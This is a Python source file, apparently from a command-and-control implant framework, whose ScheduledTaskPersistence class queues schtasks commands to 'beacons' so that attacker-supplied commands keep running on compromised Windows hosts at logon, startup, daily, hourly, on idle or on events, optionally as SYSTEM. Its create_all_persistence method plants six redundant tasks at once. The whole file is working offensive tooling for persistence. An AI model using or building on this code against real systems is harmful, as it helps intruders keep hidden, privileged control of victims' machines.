"""
Scheduled Task Persistence — Create persistent scheduled tasks
"""

import time
from typing import Dict, List, Optional, Any

import sys
import os
sys.path.append(os.path.dirname(os.path.dirname(os.path.dirname(os.path.abspath(__file__)))))

from core.server import manager, db


class ScheduledTaskPersistence:
    """
    Scheduled task persistence module
    
    Methods:
    - On logon
    - On startup
    - Daily
    - Hourly
    - On idle
    - On event
    - Custom triggers
    - Run as SYSTEM
    """
    
    @staticmethod
    def create_onlogon(implant_id: str, name: str, command: str,
                       delay: str = "PT1M", system: bool = False) -> Optional[int]:
        """
        Create task that runs at user logon
        
        Args:
            implant_id: Beacon ID
            name: Task name
            command: Command to execute
            delay: Delay (ISO duration)
            system: Run as SYSTEM
            
        Returns:
            Task ID or None
        """
        ru = "SYSTEM" if system else ""
        if system:
            return manager.add_task(
                implant_id,
                f'schtasks /create /tn "{name}" /tr "{command}" /sc onlogon /delay {delay} /ru SYSTEM /f'
            )
        else:
            return manager.add_task(
                implant_id,
                f'schtasks /create /tn "{name}" /tr "{command}" /sc onlogon /delay {delay} /f'
            )
    
    @staticmethod
    def create_onstartup(implant_id: str, name: str, command: str,
                         system: bool = False) -> Optional[int]:
        """
        Create task that runs at system startup
        
        Args:
            implant_id: Beacon ID
            name: Task name
            command: Command to execute
            system: Run as SYSTEM
            
        Returns:
            Task ID or None
        """
        if system:
            return manager.add_task(
                implant_id,
                f'schtasks /create /tn "{name}" /tr "{command}" /sc onstart /ru SYSTEM /f'
            )
        else:
            return manager.add_task(
                implant_id,
                f'schtasks /create /tn "{name}" /tr "{command}" /sc onstart /f'
            )
    
    @staticmethod
    def create_daily(implant_id: str, name: str, command: str,
                     time: str = "09:00", system: bool = False) -> Optional[int]:
        """
        Create daily task
        
        Args:
            implant_id: Beacon ID
            name: Task name
            command: Command to execute
            time: Time (HH:MM)
            system: Run as SYSTEM
            
        Returns:
            Task ID or None
        """
        if system:
            return manager.add_task(
                implant_id,
                f'schtasks /create /tn "{name}" /tr "{command}" /sc daily /st {time} /ru SYSTEM /f'
            )
        else:
            return manager.add_task(
                implant_id,
                f'schtasks /create /tn "{name}" /tr "{command}" /sc daily /st {time} /f'
            )
    
    @staticmethod
    def create_hourly(implant_id: str, name: str, command: str,
                      system: bool = False) -> Optional[int]:
        """
        Create hourly task
        
        Args:
            implant_id: Beacon ID
            name: Task name
            command: Command to execute
            system: Run as SYSTEM
            
        Returns:
            Task ID or None
        """
        if system:
            return manager.add_task(
                implant_id,
                f'schtasks /create /tn "{name}" /tr "{command}" /sc hourly /ru SYSTEM /f'
            )
        else:
            return manager.add_task(
                implant_id,
                f'schtasks /create /tn "{name}" /tr "{command}" /sc hourly /f'
            )
    
    @staticmethod
    def create_onidle(implant_id: str, name: str, command: str,
                      idle_time: str = "PT10M", system: bool = False) -> Optional[int]:
        """
        Create task that runs when system is idle
        
        Args:
            implant_id: Beacon ID
            name: Task name
            command: Command to execute
            idle_time: Idle time (ISO duration)
            system: Run as SYSTEM
            
        Returns:
            Task ID or None
        """
        if system:
            return manager.add_task(
                implant_id,
                f'schtasks /create /tn "{name}" /tr "{command}" /sc onidle /i {idle_time} /ru SYSTEM /f'
            )
        else:
            return manager.add_task(
                implant_id,
                f'schtasks /create /tn "{name}" /tr "{command}" /sc onidle /i {idle_time} /f'
            )
    
    @staticmethod
    def create_onevent(implant_id: str, name: str, command: str,
                       event_log: str, source: str, event_id: int,
                       system: bool = False) -> Optional[int]:
        """
        Create task that runs on event
        
        Args:
            implant_id: Beacon ID
            name: Task name
            command: Command to execute
            event_log: Event log name
            source: Event source
            event_id: Event ID
            system: Run as SYSTEM
            
        Returns:
            Task ID or None
        """
        query = f"*[System/EventID={event_id}]"
        if system:
            return manager.add_task(
                implant_id,
                f'schtasks /create /tn "{name}" /tr "{command}" /sc onevent /ec {event_log} /mo "{query}" /ru SYSTEM /f'
            )
        else:
            return manager.add_task(
                implant_id,
                f'schtasks /create /tn "{name}" /tr "{command}" /sc onevent /ec {event_log} /mo "{query}" /f'
            )
    
    @staticmethod
    def create_custom(implant_id: str, name: str, command: str,
                      schedule: str, options: str = "", system: bool = False) -> Optional[int]:
        """
        Create task with custom schedule
        
        Args:
            implant_id: Beacon ID
            name: Task name
            command: Command to execute
            schedule: Schedule string (e.g., "15:00" or "1st Monday")
            options: Additional options
            system: Run as SYSTEM
            
        Returns:
            Task ID or None
        """
        if system:
            return manager.add_task(
                implant_id,
                f'schtasks /create /tn "{name}" /tr "{command}" /sc {schedule} {options} /ru SYSTEM /f'
            )
        else:
            return manager.add_task(
                implant_id,
                f'schtasks /create /tn "{name}" /tr "{command}" /sc {schedule} {options} /f'
            )
    
    @staticmethod
    def create_with_xml(implant_id: str, name: str, xml_path: str) -> Optional[int]:
        """
        Create task from XML file
        
        Args:
            implant_id: Beacon ID
            name: Task name
            xml_path: XML file path
            
        Returns:
            Task ID or None
        """
        return manager.add_task(
            implant_id,
            f'schtasks /create /tn "{name}" /xml "{xml_path}" /f'
        )
    
    @staticmethod
    def delete(implant_id: str, name: str) -> Optional[int]:
        """
        Delete a scheduled task
        
        Args:
            implant_id: Beacon ID
            name: Task name
            
        Returns:
            Task ID or None
        """
        return manager.add_task(
            implant_id,
            f'schtasks /delete /tn "{name}" /f'
        )
    
    @staticmethod
    def run(implant_id: str, name: str) -> Optional[int]:
        """
        Run a scheduled task immediately
        
        Args:
            implant_id: Beacon ID
            name: Task name
            
        Returns:
            Task ID or None
        """
        return manager.add_task(
            implant_id,
            f'schtasks /run /tn "{name}"'
        )
    
    @staticmethod
    def check(implant_id: str, name: str) -> Optional[int]:
        """
        Check if task exists
        
        Args:
            implant_id: Beacon ID
            name: Task name
            
        Returns:
            Task ID or None
        """
        return manager.add_task(
            implant_id,
            f'schtasks /query /tn "{name}"'
        )
    
    @staticmethod
    def create_all_persistence(implant_id: str, name: str, command: str) -> Dict[str, Optional[int]]:
        """
        Create all scheduled task persistence methods
        
        Args:
            implant_id: Beacon ID
            name: Task name base
            command: Command to execute
            
        Returns:
            Dictionary of task IDs
        """
        results = {}
        results["onlogon"] = ScheduledTaskPersistence.create_onlogon(implant_id, f"{name}_logon", command)
        results["onlogon_system"] = ScheduledTaskPersistence.create_onlogon(implant_id, f"{name}_logon_sys", command, system=True)
        results["onstartup"] = ScheduledTaskPersistence.create_onstartup(implant_id, f"{name}_startup", command)
        results["onstartup_system"] = ScheduledTaskPersistence.create_onstartup(implant_id, f"{name}_startup_sys", command, system=True)
        results["daily"] = ScheduledTaskPersistence.create_daily(implant_id, f"{name}_daily", command)
        results["hourly"] = ScheduledTaskPersistence.create_hourly(implant_id, f"{name}_hourly", command)
        return results
